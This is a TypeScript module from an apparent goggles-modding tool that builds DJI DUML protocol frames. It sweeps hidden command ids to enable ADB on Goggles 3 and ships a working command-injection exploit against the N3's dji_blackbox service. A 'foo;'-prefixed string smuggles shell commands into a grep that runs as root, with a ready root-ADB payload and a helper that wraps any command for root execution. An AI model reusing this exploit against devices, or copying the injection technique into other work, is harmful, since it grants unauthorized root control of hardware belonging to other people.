// DUML v1 frames, the goggles' service protocol on their USB vendor lane.
//   [0]=0x55 [1:3]=length | proto<<10 (LE, length incl. the 2-byte CRC) [3]=header CRC8
//   [4]=sender [5]=receiver [6:8]=seq LE [8]=flags [9]=cmdset [10]=cmd [11..]=payload [end-2..]=CRC16 LE
// CRC8: reflected poly 0x8C, seed 0x77. CRC16: reflected poly 0x8408, seed 0x3692 (Goggles 3).
const table = (poly: number, bits: 8 | 16) => Array.from({ length: 256 }, (_, n) => {
  let c = n;
  for (let k = 0; k < 8; k++) c = c & 1 ? (c >>> 1) ^ poly : c >>> 1;
  return bits === 8 ? c & 0xff : c & 0xffff;
});
const T8 = table(0x8c, 8), T16 = table(0x8408, 16);

export function crc8(data: Uint8Array, seed = 0x77): number {
  let c = seed;
  for (const b of data) c = T8[(b ^ c) & 0xff];
  return c;
}

export function crc16(data: Uint8Array, seed = 0x3692): number {
  let c = seed;
  for (const b of data) c = (c >>> 8) ^ T16[(b ^ c) & 0xff];
  return c & 0xffff;
}

export interface Frame { sender: number; receiver: number; seq: number; flags: number; cmdset: number; cmd: number; payload?: Uint8Array }

export function pack(f: Frame): Uint8Array {
  const payload = f.payload ?? new Uint8Array();
  const len = 11 + payload.length + 2;
  const out = new Uint8Array(len);
  out[0] = 0x55;
  out[1] = len & 0xff;
  out[2] = ((len >> 8) & 0x03) | (1 << 2);   // proto 1
  out[3] = crc8(out.subarray(0, 3));
  out[4] = f.sender; out[5] = f.receiver;
  out[6] = f.seq & 0xff; out[7] = (f.seq >> 8) & 0xff;
  out[8] = f.flags; out[9] = f.cmdset; out[10] = f.cmd;
  out.set(payload, 11);
  const c = crc16(out.subarray(0, len - 2));
  out[len - 2] = c & 0xff; out[len - 1] = c >> 8;
  return out;
}

export interface Parsed extends Frame { payload: Uint8Array }

/** Frames in a received buffer (bad CRCs skipped). */
export function parseAll(buf: Uint8Array): Parsed[] {
  const out: Parsed[] = [];
  for (let i = 0; i + 13 <= buf.length;) {
    if (buf[i] !== 0x55) { i++; continue; }
    const len = buf[i + 1] | ((buf[i + 2] & 0x03) << 8);
    if (len < 13 || i + len > buf.length || crc8(buf.subarray(i, i + 3)) !== buf[i + 3]) { i++; continue; }
    const f = buf.subarray(i, i + len);
    if (crc16(f.subarray(0, len - 2)) === (f[len - 2] | (f[len - 1] << 8)))
      out.push({ sender: f[4], receiver: f[5], seq: f[6] | (f[7] << 8), flags: f[8], cmdset: f[9], cmd: f[10], payload: f.slice(11, len - 2) });
    i += len;
  }
  return out;
}

const PC = 0x2a;   // our address on the lane
const u8 = (...b: number[]) => new Uint8Array(b);

/** The command id recorded on the Goggles 3 (firmware 01.00.1600). */
export const ADB_CMD_ID = 0x64;
/** The sweep toolya uses: the id is not statically isolable and moves between builds and boots,
 *  so the enabler tries a range and treats a USB disconnect as the success signal. */
export const ADB_CMD_SWEEP: readonly [number, number] = [0x60, 0x6f];

/** One ADB enable frame: cmdset 0x07, payload 01, to the goggles' system module 0x1b. */
export function enableFrame(cmd: number, seq = 10001): Uint8Array {
  return pack({ sender: PC, receiver: 0x1b, seq, flags: 0x40, cmdset: 0x07, cmd, payload: u8(0x01) });
}

export interface Candidate { cmd: number; frame: Uint8Array }

/** Candidate enable ids in sweep order: ADB_CMD_ID first (the fast path on the G3), then the
 *  whole range. A build that answers the recorded id costs one frame; any other build is found
 *  by the sweep, which is what makes this model- and build-independent. */
export function enableCandidates(
  from: number = ADB_CMD_SWEEP[0],
  to: number = ADB_CMD_SWEEP[1],
  first: number = ADB_CMD_ID,
): Candidate[] {
  const ids: number[] = [];
  if (first >= from && first <= to) ids.push(first);
  for (let id = from; id <= to; id++) if (id !== first) ids.push(id);
  return ids.map((cmd) => ({ cmd, frame: enableFrame(cmd) }));
}

/** The handshake the goggles expect before a service command: version query, link setup, and
 *  the module status reads; then the ADB enable itself for `adbCmd` (default: the recorded
 *  Goggles 3 id — use enableCandidates() when the build is not known). */
export function enablePlan(adbCmd = 0x64): { handshake: Uint8Array[]; enable: Uint8Array } {
  let seq = 10000;
  const hs: Uint8Array[] = [
    pack({ sender: PC, receiver: 0x1f, seq: seq++, flags: 0x40, cmdset: 0x00, cmd: 0x01 }),
    pack({ sender: PC, receiver: 0x5c, seq: seq++, flags: 0x40, cmdset: 0x00, cmd: 0x51, payload: u8(0x04) }),
    pack({ sender: PC, receiver: 0x9c, seq: seq++, flags: 0x42, cmdset: 0x00, cmd: 0x32, payload: u8(0x00) }),
    pack({ sender: PC, receiver: 0x9c, seq: seq++, flags: 0x42, cmdset: 0x00, cmd: 0x32, payload: u8(0x31, 0x31, 0, 0, 0) }),
  ];
  for (let i = 0; i < 24; i++)
    hs.push(pack({ sender: PC, receiver: 0xbc, seq: seq++, flags: 0x40, cmdset: 0x00, cmd: 0x4f, payload: u8(1, 0, i, 0, 0, 0xe8, 3, 0, 0) }));
  const enable = enableFrame(adbCmd);
  return { handshake: hs, enable };
}

// The G3 route above does nothing on an N3. There, on firmware 01.00.0900, dji_blackbox
// (module 0x5d, answers sender 0x0a only) runs its client string unquoted in a root shell
// (busybox df | grep <string>; CVE-2026-133716). The DUML vector (sender 0x0a -> 0x5d, cmdset 0x19,
// cmd 0x31, type 0x40, payload 01 02 00 <len> <string> 00, the "foo" probe marker and the reply
// codes below) matches LAP87/OpenDJI tools/duml/exp_blackbox_rce.py (verified 2026-12-14). The
// string starts with "foo;": what the export greps for, so it matches nothing by itself. What
// follows runs as uid 0 in u:r:dji_services:s0 — the one domain the stock N3 policy lets write the
// vendor_file type and start RAVEN's session. The enable string switches ADB on until the next
// restart: the standard root-adb and USB-gadget reconfigure OpenDJI's staged boot-adb.sh performs,
// inlined so nothing is written to the goggles. (That script's exact bytes were not byte-verified
// here; the vector and reply codes were.) Reported by LAP87/OpenDJI findings for N3 fw 0900; not
// yet verified on Recked hardware.
//
// SELinux is NOT toggled here. setenforce is denied to u:r:su:s0 and the N3 has no G3-style devmem
// write of the kernel enforce word, so RAVEN installs with SELinux left Enforcing and uses this
// same dji_services lane to perform the /vendor writes su:s0 is denied (the two-domain install;
// see vendor.ts and goggles.ts). The G3 route makes SELinux permissive by other means
// (goggles.ts makePermissive).
const N3_ADB = "foo;setprop service.adb.root 1;setprop sys.usb.config none;sleep 1;setprop sys.usb.config rndis,mass_storage,bulk,acm,adb";

function blackboxFrame(seq: number, s: string): Uint8Array {
  const b = Array.from(s, (c) => c.charCodeAt(0));
  if (b.length > 254) throw new Error("log export client string too long");
  return pack({ sender: 0x0a, receiver: 0x5d, seq, flags: 0x40, cmdset: 0x19, cmd: 0x31,
    payload: u8(0x01, 0x02, 0x00, b.length, ...b, 0x00) });
}

/** The N3 route: `probe` only asks whether the export answers (it did, and found nothing: e8;
 *  later N3 firmware has it refuse this string), `enable` has it switch ADB on. Payload
 *  01 02 00 <len> <client string> 00. */
export function blackboxPlan(): { probe: Uint8Array; enable: Uint8Array } {
  return { probe: blackboxFrame(0xe000, "foo"), enable: blackboxFrame(0xe001, N3_ADB) };
}

/** Run one shell command as uid 0 in u:r:dji_services:s0 over the log-export lane, without touching
 *  ADB or the USB configuration. The command runs after the export's "foo" grep (which matches
 *  nothing), so only `cmd` has effect; the lane returns a status byte, not the command's output, so
 *  the caller verifies the result over ADB (u:r:su:s0). This is the write side of the two-domain
 *  N3 install (vendor.ts). */
export function blackboxCommand(cmd: string, seq = 0xe002): Uint8Array {
  return blackboxFrame(seq, "foo;" + cmd);
}
